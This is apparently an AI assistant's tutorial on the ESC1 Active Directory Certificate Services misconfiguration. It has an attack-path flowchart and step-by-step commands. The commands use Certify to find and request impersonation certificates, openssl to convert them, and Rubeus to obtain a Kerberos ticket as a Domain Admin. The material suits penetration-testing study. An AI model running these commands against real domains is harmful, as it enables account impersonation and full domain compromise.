Here's a concise breakdown following your requested format.

### Short Intro to ESC1

ESC1 is a critical misconfiguration in Active Directory Certificate Services (AD CS). It allows any low-privileged domain user to request a certificate that lets them impersonate *any* other user in the domain—including a Domain Admin—simply by typing in the target's name. This happens when a certificate template grants broad enrollment rights, allows the certificate to be used for authentication, and, crucially, lets the requester arbitrarily define the identity on the certificate.

---

### Map

This map outlines the logical attack path, from discovery to compromise.

```mermaid
flowchart TD
    A[Start: Unprivileged Domain User] --> B{Find Vulnerable<br>Certificate Template}
    
    B -- ESC1 Conditions Met? --> C[Yes: Template allows<br>Low-Privileged Enrollment<br>+ Authentication EKU<br>+ Enrollee Supplies Subject]
    
    C --> D[Request Certificate<br>as Target User<br>e.g., Domain Admin]
    
    D --> E[CA Issues Certificate<br>for Target Identity]
    
    E --> F[Authenticate with Certificate<br>Obtain TGT / NTLM Hash]
    
    F --> G[End: Full Compromise<br>of Target Account]
    
    B -- No --> H[Move to Next Template<br>or Attack Path]
```

---

### Steps of Exploitation with Short Explanation

Here is the practical attack flow, typically performed with the `Certify` tool, assuming you are an attacker with a standard domain user account.

| Step | Action | Short Explanation |
| :--- | :--- | :--- |
| **1. Reconnaissance** | `Certify.exe find /vulnerable` | Scan the AD environment to identify certificate templates where you have enrollment rights. You're filtering for the specific ESC1 vulnerability. |
| **2. Verify the Kill Chain** | Manually check the template's properties or read `Certify`'s output. | Confirm three things: **a)** You can enroll, **b)** the EKU includes `Client Authentication`, and **c)** the flag `ENROLLEE_SUPPLIES_SUBJECT` is `True`. |
| **3. Request Impersonation Certificate** | `Certify.exe request /ca:CA-SERVER\CA-NAME /template:VulnerableTemplate /altname:DOMAIN\TargetUser` | This is the core exploit. You tell the CA, "Issue me a certificate for this vulnerable template, but put the `TargetUser`'s name on it." The misconfigured CA complies. |
| **4. Convert Certificate (if needed)** | `openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx` | The output from `Certify` is often a `.pem` file. You must convert it to a `.pfx` (PKCS#12) file that Windows can use for authentication. |
| **5. Impersonate & Authenticate** | `Rubeus.exe asktgt /user:TargetUser /certificate:cert.pfx /password:""` | Use the malicious certificate to request a Kerberos Ticket Granting Ticket (TGT) from the Domain Controller. The DC sees the certificate says "TargetUser" and issues you a TGT for that account. |
| **6. Domain Dominance** | Pass the ticket into your session or use it with tools like Mimikatz. | You now effectively *are* the target user. If you impersonated a Domain Admin, you have full control over the domain. |
